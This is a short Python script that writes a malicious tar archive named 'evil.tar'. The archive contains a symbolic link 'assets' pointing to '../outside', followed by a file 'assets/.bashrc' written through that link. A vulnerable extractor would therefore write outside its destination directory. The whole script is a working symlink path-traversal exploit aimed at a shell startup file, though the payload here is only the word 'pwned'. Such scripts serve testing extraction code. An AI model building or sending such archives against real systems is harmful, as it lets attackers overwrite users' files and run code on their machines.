"""Write evil.tar: a symbolic link to ../outside, then a file written "inside" it."""

import io
import tarfile

with tarfile.open("evil.tar", "w") as tf:
    link = tarfile.TarInfo("assets")
    link.type, link.linkname = tarfile.SYMTYPE, "../outside"
    tf.addfile(link)
    data = b"pwned\n"
    f = tarfile.TarInfo("assets/.bashrc")
    f.size = len(data)
    tf.addfile(f, io.BytesIO(data))
print("wrote evil.tar: assets -> ../outside, then assets/.bashrc")
